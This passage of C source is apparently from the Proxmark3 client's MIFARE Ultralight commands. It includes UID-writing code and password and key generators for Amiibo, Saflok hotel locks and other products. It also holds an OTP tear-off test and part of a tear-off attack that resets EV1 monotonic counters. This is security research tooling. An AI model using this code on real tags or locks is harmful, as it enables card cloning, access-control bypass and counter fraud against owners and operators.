    if (WaitForResponseTimeout(CMD_HF_ISO14443A_GET_CONFIG, &resp, 2000) == false) {
        PrintAndLogEx(WARNING, "command execute timeout");
        return PM3_ETIMEOUT;
    }
    memcpy(&config, resp.data.asBytes, sizeof(hf14a_config_t));
    int8_t oldconfig_bcc = config.forcebcc;
    if (oldconfig_bcc != 2) {
        config.forcebcc = 2;
        SendCommandNG(CMD_HF_ISO14443A_SET_CONFIG, (uint8_t *)&config, sizeof(hf14a_config_t));
    }

    // block 0.
    memcpy(packetw.data, uid, 3);
    packetw.data[3] =  0x88 ^ uid[0] ^ uid[1] ^ uid[2];
    packetw.block_no = 0;
    clearCommandBuffer();
    SendCommandNG(CMD_HF_MIFAREU_WRITEBL, (uint8_t *)&packetw, sizeof(packetw));
    if (WaitForResponseTimeout(CMD_HF_MIFAREU_WRITEBL, &resp, 1500) == false) {
        PrintAndLogEx(WARNING, "Command execute timeout");
        return PM3_ETIMEOUT;
    }

    // block 1.
    memcpy(packetw.data, uid + 3, 4);
    packetw.block_no = 1;
    clearCommandBuffer();
    SendCommandNG(CMD_HF_MIFAREU_WRITEBL, (uint8_t *)&packetw, sizeof(packetw));
    if (WaitForResponseTimeout(CMD_HF_MIFAREU_WRITEBL, &resp, 1500) == false) {
        PrintAndLogEx(WARNING, "Command execute timeout");
        return PM3_ETIMEOUT;
    }

    // block 2.
    packetw.data[0] = uid[3] ^ uid[4] ^ uid[5] ^ uid[6];
    memcpy(packetw.data + 1, oldblock2 + 1, 3);
    packetw.block_no = 2;
    clearCommandBuffer();
    SendCommandNG(CMD_HF_MIFAREU_WRITEBL, (uint8_t *)&packetw, sizeof(packetw));
    if (WaitForResponseTimeout(CMD_HF_MIFAREU_WRITEBL, &resp, 1500) == false) {
        PrintAndLogEx(WARNING, "Command execute timeout");
        return PM3_ETIMEOUT;
    }

    // restore BCC config
    if (oldconfig_bcc != 2) {
        config.forcebcc = oldconfig_bcc;
        SendCommandNG(CMD_HF_ISO14443A_SET_CONFIG, (uint8_t *)&config, sizeof(hf14a_config_t));
    }
    return PM3_SUCCESS;
}

static int CmdHF14AMfUKeyGen(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu keygen",
                  "Calculate MFC keys based ",
                  "hf mfu keygen -r\n"
                  "hf mfu keygen --uid 11223344556677"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str0("u", "uid", "<hex>", "<4|7> hex byte UID"),
        arg_lit0("r", NULL, "Read UID from tag"),
        arg_u64_0("b", "blk", "<dec>", "Block number"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    int ulen = 0;
    uint8_t uid[7];
    CLIGetHexWithReturn(ctx, 1, uid, &ulen);
    bool read_tag = arg_get_lit(ctx, 2);
    uint8_t block = arg_get_u64_def(ctx, 3, 1) & 0xFF;
    CLIParserFree(ctx);

    if (read_tag) {
        // read uid from tag
        clearCommandBuffer();
        SendIso14aReader(ISO14A_CONNECT | ISO14A_CLEARTRACE | ISO14A_NO_RATS, NULL, 0);
        PacketResponseNG resp;
        uint8_t sel_6133 = 0;
        if (WaitForIso14aReply(&resp, 2500, NULL, &sel_6133) == false) {
            PrintAndLogEx(WARNING, "timeout while waiting for reply");
            return PM3_ETIMEOUT;
        }

        iso14a_card_select_t card;
        memcpy(&card, (iso14a_card_select_t *)resp.data.asBytes, sizeof(iso14a_card_select_t));

        uint64_t select_status = sel_6133;
        // 0: couldn't read,
        // 1: OK, with ATS
        // 2: OK, no ATS
        // 3: proprietary Anticollision

        if (select_status == 0) {
            PrintAndLogEx(WARNING, "iso14443a card select failed");
            return PM3_ESOFT;
        }

        if (card.uidlen != 4 && card.uidlen != 7) {
            PrintAndLogEx(WARNING, "Wrong sized UID, expected 4|7 bytes got %d", card.uidlen);
            return PM3_ESOFT;
        }
        ulen = card.uidlen;
        memcpy(uid, card.uid, card.uidlen);
    } else {
        if (ulen != 4 && ulen != 7) {
            PrintAndLogEx(ERR, "Must supply 4 or 7 hex byte uid");
            return PM3_EINVARG;
        }
    }

    uint8_t iv[8] = { 0x00 };

    uint8_t mifarekeyA[] = { 0xA0, 0xA1, 0xA2, 0xA3, 0xA4, 0xA5 };
    uint8_t mifarekeyB[] = { 0xB0, 0xB1, 0xB2, 0xB3, 0xB4, 0xB5 };
    uint8_t dkeyA[8] = { 0x00 };
    uint8_t dkeyB[8] = { 0x00 };

    uint8_t masterkey[] = { 0x00, 0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff };
    uint8_t mix[8] = { 0x00 };
    uint8_t divkey[8] = { 0x00 };

    memcpy(mix, mifarekeyA, 4);

    mix[4] = mifarekeyA[4] ^ uid[0];
    mix[5] = mifarekeyA[5] ^ uid[1];
    mix[6] = block ^ uid[2];
    mix[7] = uid[3];

    mbedtls_des3_context ctx_des3;
    mbedtls_des3_set2key_enc(&ctx_des3, masterkey);

    mbedtls_des3_crypt_cbc(&ctx_des3  // des3_context
                           , MBEDTLS_DES_ENCRYPT    // int mode
                           , sizeof(mix)    // length
                           , iv             // iv[8]
                           , mix            // input
                           , divkey         // output
                          );

    PrintAndLogEx(SUCCESS, "-- 3DES version");
    PrintAndLogEx(SUCCESS, "Masterkey......... %s", sprint_hex(masterkey, sizeof(masterkey)));
    PrintAndLogEx(SUCCESS, "UID............... %s", sprint_hex(uid, ulen));
    PrintAndLogEx(SUCCESS, "block............. %0d", block);
    PrintAndLogEx(SUCCESS, "Mifare key........ %s", sprint_hex(mifarekeyA, sizeof(mifarekeyA)));
    PrintAndLogEx(SUCCESS, "Message........... %s", sprint_hex(mix, sizeof(mix)));
    PrintAndLogEx(SUCCESS, "Diversified key... %s", sprint_hex(divkey + 1, 6));

    for (int i = 0; i < ARRAYLEN(mifarekeyA); ++i) {
        dkeyA[i]  = (mifarekeyA[i] << 1) & 0xff;
        dkeyA[6] |= ((mifarekeyA[i] >> 7) & 1) << (i + 1);
    }

    for (int i = 0; i < ARRAYLEN(mifarekeyB); ++i) {
        dkeyB[1]  |= ((mifarekeyB[i] >> 7) & 1) << (i + 1);
        dkeyB[2 + i] = (mifarekeyB[i] << 1) & 0xff;
    }

    uint8_t zeros[8] = {0x00};
    uint8_t newpwd[8] = {0x00};
    uint8_t dmkey[24] = {0x00};
    memcpy(dmkey, dkeyA, 8);
    memcpy(dmkey + 8, dkeyB, 8);
    memcpy(dmkey + 16, dkeyA, 8);
    memset(iv, 0x00, 8);

    mbedtls_des3_set3key_enc(&ctx_des3, dmkey);

    mbedtls_des3_crypt_cbc(&ctx_des3  // des3_context
                           , MBEDTLS_DES_ENCRYPT    // int mode
                           , sizeof(newpwd) // length
                           , iv             // iv[8]
                           , zeros         // input
                           , newpwd         // output
                          );

    PrintAndLogEx(SUCCESS, "\n-- DES version");
    PrintAndLogEx(SUCCESS, "MIFARE dkeyA...... %s", sprint_hex(dkeyA, sizeof(dkeyA)));
    PrintAndLogEx(SUCCESS, "MIFARE dkeyB...... %s", sprint_hex(dkeyB, sizeof(dkeyB)));
    PrintAndLogEx(SUCCESS, "MIFARE ABA........ %s", sprint_hex(dmkey, sizeof(dmkey)));
    PrintAndLogEx(SUCCESS, "MIFARE PWD........ %s", sprint_hex(newpwd, sizeof(newpwd)));

    mbedtls_des3_free(&ctx_des3);

    mbedtls_aes_context ctx_aes;
    uint8_t aes_iv[16] = { 0x00 };
    uint8_t aes_masterkey[] = { 0x00, 0x11, 0x12, 0x13, 0x14, 0x15, 0x16, 0x17, 0x18, 0x19, 0x1A, 0x1B, 0x1C, 0x1D, 0x1E, 0x1F };
    uint8_t aes_input[16] = {0x01, 0x04, 0x2A, 0x2E, 0x19, 0x70, 0x1C, 0x80, 0x01, 0x04, 0x2A, 0x2E, 0x19, 0x70, 0x1C, 0x80};
    uint8_t aes_output[16] = {0x00};
    mbedtls_aes_setkey_enc(&ctx_aes, aes_masterkey, 128);
    mbedtls_aes_crypt_cbc(&ctx_aes, MBEDTLS_AES_ENCRYPT, 16, aes_iv, aes_input, aes_output);
    mbedtls_aes_free(&ctx_aes);

    PrintAndLogEx(SUCCESS, "\n-- AES version");
    PrintAndLogEx(SUCCESS, "MIFARE AES mk..... %s", sprint_hex(aes_masterkey, sizeof(aes_masterkey)));
    PrintAndLogEx(SUCCESS, "MIFARE Div........ %s", sprint_hex(aes_output, sizeof(aes_output)));

    // next. from the diversify_key method.
    return PM3_SUCCESS;
}

static int CmdHF14AMfUPwdGen(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu pwdgen",
                  "Generate different passwords from known pwdgen algos.\n"
                  "Reads UID and Philips MFG string from the tag, or works offline with `--uid`.",
                  "hf mfu pwdgen                          -> read from tag\n"
                  "hf mfu pwdgen --uid 11223344556677     -> offline\n"
                  "hf mfu pwdgen --uid 040D4B5AC57181 --mfg 3231303632382035324D  -> offline, Philips pwd FBCFACC1\n"
                  "hf mfu pwdgen --test"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str0("u", "uid", "<hex>", "UID ( 7 hex bytes ), offline"),
        arg_str0(NULL, "mfg", "<hex>", "Philips toothbrush MFG string, pages 21-23 bytes 2..11 ( 10 hex bytes )"),
        arg_lit0(NULL, "test", "self test"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    int u_len = 0;
    uint8_t uid[7] = {0x00};
    CLIGetHexWithReturn(ctx, 1, uid, &u_len);
    int mfg_len = 0;
    uint8_t philips_mfg[10] = {0};
    CLIGetHexWithReturn(ctx, 2, philips_mfg, &mfg_len);
    bool selftest = arg_get_lit(ctx, 3);
    CLIParserFree(ctx);

    if (selftest) {
        return generator_selftest();
    }

    if (mfg_len && mfg_len != sizeof(philips_mfg)) {
        PrintAndLogEx(WARNING, "MFG must be 10 hex bytes");
        return PM3_EINVARG;
    }

    if (mfg_len && u_len == 0) {
        PrintAndLogEx(WARNING, "`--mfg` needs `--uid`");
        return PM3_EINVARG;
    }

    if (u_len == 0) {

        if (g_session.pm3_present == false) {
            PrintAndLogEx(WARNING, "Offline, use `--uid`");
            return PM3_ENOTTY;
        }

        // read uid from tag
        int res = ul_read_uid(uid);
        if (res == PM3_ELENGTH) {
            // got 4 byte UID, lets adapt to 7 bytes :)
            memset(uid + 4, 0x00, 3);
            u_len = 7;
        } else {

            if (res != PM3_SUCCESS) {
                return res;
            }

            iso14a_card_select_t card;
            if (ul_select(&card)) {
                // Philips toothbrush needs page 0x21-0x23
                uint8_t data[16] = {0x00};
                int status = ul_read(0x21, data, sizeof(data), false);
                if (status <= 0) {
                    PrintAndLogEx(DEBUG, "Error: tag didn't answer to READ");
                } else if (status == 16) {
                    memcpy(philips_mfg, data + 2, sizeof(philips_mfg));
                }
                DropField();
            }
        }
    } else {
        if (u_len != 7 && u_len != 4) {
            PrintAndLogEx(WARNING, "Key must be 7 hex bytes");
            return PM3_EINVARG;
        } else if (u_len == 4) {
            // adapt to 7 bytes :)
            memset(uid + 4, 0x00, 3);
            u_len = 7;
        }
    }

    PrintAndLogEx(INFO, "-------------------------------------");
    PrintAndLogEx(INFO, " UID 4b... " _YELLOW_("%s"), sprint_hex(uid, 4));
    PrintAndLogEx(INFO, " UID 7b... " _YELLOW_("%s"), sprint_hex(uid, 7));
    PrintAndLogEx(INFO, "-------------------------------------");
    PrintAndLogEx(INFO, " algo                 pwd        pack");
    PrintAndLogEx(INFO, "-------------------------------+-----");
    PrintAndLogEx(INFO, " Transport EV1....... %08X | %04X", ul_ev1_pwdgenA(uid), ul_ev1_packgenA(uid));
    PrintAndLogEx(INFO, " Amiibo.............. %08X | %04X", ul_ev1_pwdgenB(uid), ul_ev1_packgenB(uid));
    PrintAndLogEx(INFO, " Lego Dimension...... %08X | %04X", ul_ev1_pwdgenC(uid), ul_ev1_packgenC(uid));
    PrintAndLogEx(INFO, " XYZ 3D printer...... %08X | %04X", ul_ev1_pwdgenD(uid), ul_ev1_packgenD(uid));
    PrintAndLogEx(INFO, " Xiaomi purifier..... %08X | %04X", ul_ev1_pwdgenE(uid), ul_ev1_packgenE(uid));
    PrintAndLogEx(INFO, " NTAG tools.......... %08X | %04X", ul_ev1_pwdgenF(uid), ul_ev1_packgen_def(uid));
    if (philips_mfg[0] != 0) {
        PrintAndLogEx(INFO, " Philips Toothbrush.. %08X | %04X", ul_ev1_pwdgenG(uid, philips_mfg), ul_ev1_packgenG(uid, philips_mfg));
    }
    PrintAndLogEx(INFO, "-------------------------------+-----");
    PrintAndLogEx(INFO, _CYAN_("Vingcard"));
    uint64_t key = 0;
    mfc_algo_saflok_one(uid, 0, 0, &key);
    PrintAndLogEx(INFO, " Saflok algo......... %012" PRIX64, key);
    PrintAndLogEx(INFO, " SALTO algo");
    PrintAndLogEx(INFO, " Dorma Kaba algo");
    PrintAndLogEx(INFO, " STiD algo");
    PrintAndLogEx(INFO, "-------------------------------------");
    key = 0;
    mfc_algo_bambu_one(uid, 0, MF_KEY_A, &key);
    PrintAndLogEx(INFO, " Bambu............... %012" PRIX64, key);
    return PM3_SUCCESS;
}

//
// MFU TearOff against OTP
// Moebius et al
//
static int CmdHF14AMfuOtpTearoff(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu otptear",
                  "Tear-off test against OTP block",
                  "hf mfu otptear -b 3\n"
                  "hf mfu otptear -b 3 -i 100 -s 1000\n"
                  "hf mfu otptear -b 3 -i 1 -e 200\n"
                  "hf mfu otptear -b 3 -i 100 -s 200 -e 2500 -d FFFFFFFF -t EEEEEEEE\n"
                  "hf mfu otptear -b 3 -i 100 -s 200 -e 2500 -d FFFFFFFF -t EEEEEEEE -m 00000000    -> quit when OTP is reset"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_u64_0("b", "blk", "<dec>", "target block ( def 8 )"),
        arg_u64_0("i", "inc", "<dec>", "increase time steps ( def 500 us )"),
        arg_u64_0("e", "end", "<dec>", "end time ( def 3000 us )"),
        arg_u64_0("s", "start", "<dec>", "start time ( def 0 us )"),
        arg_str0("d", "data", "<hex>", "initialise data before run ( 4 bytes )"),
        arg_str0("t", "test", "<hex>", "test write data ( 4 bytes, 00000000 by default )"),
        arg_str0("m", "match", "<hex>", "exit criteria, if block matches this value ( 4 bytes )"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    uint8_t blockno = arg_get_u32_def(ctx, 1, 8);
    uint32_t steps = arg_get_u32_def(ctx, 2, 500);
    uint32_t end = arg_get_u32_def(ctx, 3, 3000);
    uint32_t start = arg_get_u32_def(ctx, 4, 0);

    int d_len = 0;
    uint8_t data[4] = {0x00};
    CLIGetHexWithReturn(ctx, 5, data, &d_len);
    bool use_data = (d_len > 0);

    int t_len = 0;
    uint8_t test[4] = {0x00};
    CLIGetHexWithReturn(ctx, 6, test, &t_len);

    int m_len = 0;
    uint8_t match[4] = {0x00};
    CLIGetHexWithReturn(ctx, 7, match, &m_len);
    bool use_match = (m_len > 0);
    CLIParserFree(ctx);

    if (blockno < 2) {
        PrintAndLogEx(WARNING, "Block number must be larger than 2.");
        return PM3_EINVARG;
    }
    if (end < steps) {
        PrintAndLogEx(WARNING, "end time smaller than increase value");
        return PM3_EINVARG;
    }
    if (end > 65535) {
        PrintAndLogEx(WARNING, "end time - out of 1 .. 65535 range");
        return PM3_EINVARG;
    }
    if (start > (end - steps)) {
        PrintAndLogEx(WARNING, "Start time larger than ( end time + steps )");
        return PM3_EINVARG;
    }

    if (d_len && d_len != 4) {
        PrintAndLogEx(WARNING, "data must be 4 hex bytes");
        return PM3_EINVARG;
    }

    if (t_len && t_len != 4) {
        PrintAndLogEx(WARNING, "test data must be 4 hex bytes");
        return PM3_EINVARG;
    }

    if (m_len && m_len != 4) {
        PrintAndLogEx(WARNING, "match data must be 4 hex bytes");
        return PM3_EINVARG;
    }

    uint8_t teardata[4] = {0x00};
    memcpy(teardata, test, sizeof(test));

    PrintAndLogEx(INFO, "----------------- " _CYAN_("MFU Tear off") " ---------------------");
    PrintAndLogEx(INFO, "Starting Tear-off test");
    PrintAndLogEx(INFO, "Target block no: %u", blockno);
    if (use_data) {
        PrintAndLogEx(INFO, "Target initial block data : %s", sprint_hex_inrow(data, 4));
    }
    PrintAndLogEx(INFO, "Target write block data  : %s", sprint_hex_inrow(teardata, 4));
    if (use_match) {
        PrintAndLogEx(INFO, "Target match block data  : %s", sprint_hex_inrow(match, 4));
    }
    PrintAndLogEx(INFO, "----------------------------------------------------");

    bool lock_on = false;
    uint8_t pre[4] = {0};
    uint8_t post[4] = {0};
    uint32_t current = start;
    int phase_begin_clear = -1;
    int phase_end_clear = -1;
    int phase_begin_newwr = -1;
    int phase_end_newwr = -1;
    bool skip_phase1 = false;
    uint8_t retries = 0;
    uint8_t error_retries = 0;

    // read block X
    mful_readblock_t packetr = {
        .use_schann = false,
        .keytype = 0,
        .keylen = 0,
        .num_of_blocks = 1,
    };

    mful_writeblock_t packetw = {
        .block_no = blockno,
        .keytype = 0,
        .use_schann = false,
        .keylen = 0,
    };
    memcpy(packetw.data, data, sizeof(data));

    while ((current <= (end - steps)) && (error_retries < 10)) {

        if (kbd_enter_pressed()) {
            PrintAndLogEx(WARNING, "\naborted via keyboard!\n");
            break;
        }

        PrintAndLogEx(INFO, "Using tear-off delay " _GREEN_("%" PRIu32) " us", current);

        clearCommandBuffer();
        PacketResponseNG resp;

        if (use_data) {
            SendCommandNG(CMD_HF_MIFAREU_WRITEBL, (uint8_t *)&packetw, sizeof(packetw));
            if ((WaitForResponseTimeout(CMD_HF_MIFAREU_WRITEBL, &resp, 1500) == false) ||
                    (resp.status != PM3_SUCCESS)) {
                PrintAndLogEx(FAILED, "Failed to write block BEFORE");
                error_retries++;
                continue; // try again
            }
        }

        packetr.block_no = blockno;
        SendCommandNG(CMD_HF_MIFAREU_READBL, (uint8_t *)&packetr, sizeof(packetr));
        if ((WaitForResponseTimeout(CMD_HF_MIFAREU_READBL, &resp, 1500) == false) ||
                (resp.status != PM3_SUCCESS)) {
            PrintAndLogEx(FAILED, "Failed to read block BEFORE");
            error_retries++;
            continue; // try again
        }
        memcpy(post, resp.data.asBytes, sizeof(post));

        clearCommandBuffer();
        uint8_t tbuf[sizeof(mfu_otp_tearoff_t) + sizeof(teardata)] = {0};
        mfu_otp_tearoff_t *tpayload = (mfu_otp_tearoff_t *)tbuf;
        tpayload->blockno = blockno;
        tpayload->tearoff_time = current;
        memcpy(tpayload->data, teardata, sizeof(teardata));
        SendCommandNG(CMD_HF_MFU_OTP_TEAROFF, tbuf, sizeof(tbuf));

        // we be getting ACK that we are silently ignoring here..

        if (WaitForResponseTimeout(CMD_HF_MFU_OTP_TEAROFF, &resp, 2000) == false) {
            PrintAndLogEx(WARNING, "Failed");
            return PM3_ESOFT;
        }

        if (resp.status != PM3_SUCCESS) {
            PrintAndLogEx(WARNING, "Tear off reporting failure to select tag");
            error_retries++;
            continue;
        }

        clearCommandBuffer();
        SendCommandNG(CMD_HF_MIFAREU_READBL, (uint8_t *)&packetr, sizeof(packetr));
        if ((WaitForResponseTimeout(CMD_HF_MIFAREU_READBL, &resp, 1500) == false) ||
                (resp.status != PM3_SUCCESS)) {
            PrintAndLogEx(FAILED, "Failed to read block BEFORE");
            error_retries++;
            continue; // try again
        }
        memcpy(post, resp.data.asBytes, sizeof(post));

        error_retries = 0;
        char prestr[20] = {0};
        snprintf(prestr, sizeof(prestr), "%s", sprint_hex_inrow(pre, sizeof(pre)));
        char poststr[20] = {0};
        snprintf(poststr, sizeof(poststr), "%s", sprint_hex_inrow(post, sizeof(post)));

        if (memcmp(pre, post, sizeof(pre)) == 0) {

            PrintAndLogEx(INFO, "Current :           %02d ( 0x%02X ) %s"
                          , blockno
                          , blockno
                          , poststr
                         );
        } else {
            PrintAndLogEx(INFO, _CYAN_("Tear off occurred") " : %02d ( 0x%02X ) %s => " _RED_("%s")
                          , blockno
                          , blockno
                          , prestr
                          , poststr
                         );

            lock_on = true;

            uint32_t post32 = bytes_to_num(post, 4);
            uint32_t pre32 = bytes_to_num(pre, 4);

            if ((phase_begin_clear == -1) && (bitcount32(pre32) > bitcount32(post32))) {
                phase_begin_clear = current;
            }

            if ((phase_begin_clear > -1) && (phase_end_clear == -1) && (bitcount32(post32) == 0)) {
                phase_end_clear = current;
            }

            if ((current == start) && (phase_end_clear > -1)) {
                skip_phase1 = true;
            }
            // new write phase must be atleast 100us later..
            if (((bitcount32(pre32) == 0) || (phase_end_clear > -1)) && (phase_begin_newwr == -1) && (bitcount32(post32) != 0) && (skip_phase1 || (current > (phase_end_clear + 100)))) {
                phase_begin_newwr = current;
            }

            if ((phase_begin_newwr > -1) && (phase_end_newwr == -1) && (memcmp(post, teardata, sizeof(teardata)) == 0)) {
                phase_end_newwr = current;
            }
        }

        if (use_match && memcmp(post, match, sizeof(post)) == 0) {
            PrintAndLogEx(SUCCESS, "Block matches stop condition!\n");
            break;
        }

        /*  TEMPORALLY DISABLED
                uint8_t d0, d1, d2, d3;
                d0 = *resp.data.asBytes;
                d1 = *(resp.data.asBytes + 1);
                d2 = *(resp.data.asBytes + 2);
                d3 = *(resp.data.asBytes + 3);
                if ((d0 != 0xFF) || (d1 != 0xFF) || (d2 != 0xFF) || (d3 = ! 0xFF)) {
                    PrintAndLogEx(NORMAL, "---------------------------------");
                    PrintAndLogEx(NORMAL, "        EFFECT AT: %d us", actualTime);
                    PrintAndLogEx(NORMAL, "---------------------------------\n");
                }
        */
        if (start != end) {
            current += steps;
        } else {
            if (lock_on == false) {
                if (++retries == 20) {
                    current++;
                    end++;
                    start++;
                    PrintAndLogEx(INFO, _CYAN_("Retried %u times, increased delay with 1us"), retries);
                    retries = 0;
                }
            }
        }
    }

    PrintAndLogEx(INFO, "----------------------------------------------------");
    if ((phase_begin_clear > - 1) && (phase_begin_clear != start)) {
        PrintAndLogEx(INFO, "Erase phase start boundary around " _YELLOW_("%5d") " us", phase_begin_clear);
    }

    if ((phase_end_clear > - 1) && (phase_end_clear != start)) {
        PrintAndLogEx(INFO, "Erase phase end boundary around   " _YELLOW_("%5d") " us", phase_end_clear);
    }

    if (phase_begin_newwr > - 1) {
        PrintAndLogEx(INFO, "Write phase start boundary around " _YELLOW_("%5d") " us", phase_begin_newwr);
    }

    if (phase_end_newwr > - 1) {
        PrintAndLogEx(INFO, "Write phase end boundary around   " _YELLOW_("%5d") " us", phase_end_newwr);
    }
    PrintAndLogEx(NORMAL, "");
    return PM3_SUCCESS;
}


//
// Tear-off attack against the MFU EV1 monotonic counters.
// Port of the pyscript `client/pyscripts/mfuev1_counter_reset.py`,
// based on Quarkslab research "RFID Monotonic Counter Anti-Tearing Defeated"
//
#define MFU_CNT_MAX             0xFFFFFF
#define MFU_CNT_PREPARE_TARGET  0x00FFFF
#define MFU_CNT_STUCK_VALUE     6       // counter may be read as 6 after a failed tear
#define MFU_CNT_DELAY_BD_MIN    2700
#define MFU_CNT_DELAY_BD_MAX    5000
#define MFU_CNT_DELAY_BD_STEP   5
#define MFU_CNT_DELAY_00_OFFSET 10      // delay_00 = delay_bd - this offset
#define MFU_CNT_DELAY_TUNE_STEP 1
#define MFU_CNT_DELAY_TUNE_JUMP 10
#define MFU_CNT_RETRIES         3
#define MFU_CNT_RETRY_SLEEP_MS  200
#define MFU_CNT_REPAIR_ATTEMPTS 5
#define MFU_CNT_REPAIR_DELAY    2950

// attack phases
#define MFU_CNT_PHASE_DECREMENT 0
#define MFU_CNT_PHASE_PREPARE   1
#define MFU_CNT_PHASE_RESET     2

static const uint8_t mfu_cnt_incr_zero[3] = {0x00, 0x00, 0x00};
static const uint8_t mfu_cnt_incr_up1[3]  = {0x01, 0x00, 0x00};  // LE 0x000001
static const uint8_t mfu_cnt_incr_dec1[3] = {0x00, 0x01, 0x00};  // LE 0x000100

static void mfu_cnt_hex(int value, char *buf) {
    snprintf(buf, 7, "%02X%02X%02X"
             , (uint8_t)(value & 0xFF)
             , (uint8_t)((value >> 8) & 0xFF)
             , (uint8_t)((value >> 16) & 0xFF)
            );
}

// script prints the tearing byte as-is; "?" when it was not a valid answer
static void mfu_cnt_tearfmt(uint8_t tear, char *buf, size_t len) {
    if (tear == 0x00 || tear == 0xBD) {
        snprintf(buf, len, "%02X", tear);
    } else {
        snprintf(buf, len, "?");
    }
}

static int mfu_cnt_read(uint8_t counter, int *value) {
    for (int i = 0; i < MFU_CNT_RETRIES; i++) {
        iso14a_card_select_t card;
        if (ul_select(&card) == false) {
            msleep(MFU_CNT_RETRY_SLEEP_MS);
            continue;
        }

        uint8_t resp[3] = {0x00};
        int len = ulev1_readCounter(counter, resp, sizeof(resp), false);
        DropField();
        if (len == sizeof(resp)) {
            if (value) {
                *value = (resp[0] | resp[1] << 8 | resp[2] << 16);
            }
            return PM3_SUCCESS;
        }
        msleep(MFU_CNT_RETRY_SLEEP_MS);
    }
    return PM3_ESOFT;
}

// CHECK_TEARING_EVENT only ever answers 0x00 (no tear) or 0xBD (tear detected)
static int mfu_cnt_check_tearing(uint8_t counter, uint8_t *tearing) {
    for (int i = 0; i < MFU_CNT_RETRIES; i++) {
        iso14a_card_select_t card;
        if (ul_select(&card) == false) {
            msleep(MFU_CNT_RETRY_SLEEP_MS);
            continue;
        }

        uint8_t resp[1] = {0x00};
        int len = ulev1_readTearing(counter, resp, sizeof(resp));
        DropField();
        if (len == sizeof(resp) && (resp[0] == 0x00 || resp[0] == 0xBD)) {
            *tearing = resp[0];
            return PM3_SUCCESS;
        }
        msleep(MFU_CNT_RETRY_SLEEP_MS);
    }
    // no valid answer, script placeholder "?"
    *tearing = 0xFF;
    return PM3_ESOFT;
}

// INCREASE_CNT layout: A5, counter, value[3] little endian, 0x00, CRC appended
static int mfu_cnt_incr(uint8_t counter, const uint8_t value[3]) {
    iso14a_card_select_t card;
    if (ul_select(&card) == false) {
        return PM3_ESOFT;
    }

    uint8_t cmd[6] = {MIFARE_ULEV1_INCR_CNT, counter, 0x00, 0x00, 0x00, 0x00};
    memcpy(cmd + 2, value, 3);
    uint8_t resp[4] = {0x00};
    int len = ul_send_cmd_raw(cmd, sizeof(cmd), resp, sizeof(resp), false);
    DropField();
    return (len >= 0) ? PM3_SUCCESS : PM3_ESOFT;
}

// arm the generic tear-off hook for the very next raw command
static int mfu_cnt_tear_on(int delay_us) {
    if (delay_us < 1 || delay_us > 0xFFFF) {
        return PM3_EINVARG;
    }
    tearoff_params_t params = {
        .delay_us = delay_us,
        .skip = 0,
        .on = true,
        .off = false,
    };
    return handle_tearoff(&params, false);
}

static void mfu_cnt_tear_off(void) {
    tearoff_params_t params = {
        .delay_us = 0,
        .skip = 0,
        .on = false,
        .off = true,
    };
    handle_tearoff(&params, false);
}

// consolidate the antitear/tear condition into a stable state
static void mfu_cnt_normalize_tear(uint8_t counter) {
    uint8_t tear = 0;
    for (int i = 0; i < (MFU_CNT_REPAIR_ATTEMPTS * 2); i++) {
        if (mfu_cnt_check_tearing(counter, &tear) == PM3_SUCCESS) {
            return;
        }
        mfu_cnt_incr(counter, mfu_cnt_incr_zero);
    }
}

// repair a stuck antitear/tear condition
static bool mfu_cnt_repair_tear(uint8_t counter) {
    uint8_t tear = 0;
    iso14a_card_select_t card;
    ul_select(&card);   // wake card

    for (int i = 0; i < MFU_CNT_REPAIR_ATTEMPTS; i++) {
        if (mfu_cnt_check_tearing(counter, &tear) == PM3_SUCCESS) {
            return true;
        }
        mfu_cnt_incr(counter, mfu_cnt_incr_zero);
        mfu_cnt_incr(counter, mfu_cnt_incr_zero);
        msleep(MFU_CNT_RETRY_SLEEP_MS);
    }

    PrintAndLogEx(WARNING, "Attempting tear-off repair...");
    mfu_cnt_tear_on(MFU_CNT_REPAIR_DELAY);
    mfu_cnt_incr(counter, mfu_cnt_incr_up1);
    msleep(MFU_CNT_RETRY_SLEEP_MS);
    ul_select(&card);   // wake card
    return (mfu_cnt_check_tearing(counter, &tear) == PM3_SUCCESS);
}

static void mfu_cnt_decrement_step(uint8_t counter, int delay_bd, int delay_00) {
    mfu_cnt_tear_on(delay_bd);
    mfu_cnt_incr(counter, mfu_cnt_incr_dec1);
    mfu_cnt_tear_on(delay_00);
    mfu_cnt_incr(counter, mfu_cnt_incr_zero);
    mfu_cnt_tear_on(delay_bd);
    mfu_cnt_incr(counter, mfu_cnt_incr_zero);
    mfu_cnt_tear_on(delay_00);
    mfu_cnt_incr(counter, mfu_cnt_incr_zero);
    mfu_cnt_normalize_tear(counter);
}

static void mfu_cnt_reset_step(uint8_t counter, int delay_bd, int delay_00) {
    mfu_cnt_tear_on(delay_bd);
    mfu_cnt_incr(counter, mfu_cnt_incr_up1);
    mfu_cnt_tear_on(delay_00);
    mfu_cnt_incr(counter, mfu_cnt_incr_zero);
    mfu_cnt_normalize_tear(counter);
}

// tune BD delay based on counter changes, locked delay is kept as is
static int mfu_cnt_tune_delay(int delay_bd, int previous, int current, bool locked) {
    if (locked) {
        return delay_bd;
    }
    if (current == previous) {
        int up = delay_bd + MFU_CNT_DELAY_TUNE_STEP;
        return (up > MFU_CNT_DELAY_BD_MAX) ? MFU_CNT_DELAY_BD_MAX : up;
    }
    if (current - previous > MFU_CNT_DELAY_TUNE_JUMP) {
        int down = delay_bd - MFU_CNT_DELAY_TUNE_STEP;
        return (down < MFU_CNT_DELAY_BD_MIN) ? MFU_CNT_DELAY_BD_MIN : down;
    }
    return delay_bd;
}

static bool mfu_cnt_is_ev1(void) {
    iso14a_card_select_t card;
    if (ul_select(&card) == false) {
        return false;
    }

    // GET_VERSION layout: [1]=vendor, [2]=product type, [3]=subtype,
    // [4]=major version. MIFARE Ultralight EV1 -> product type 0x03,
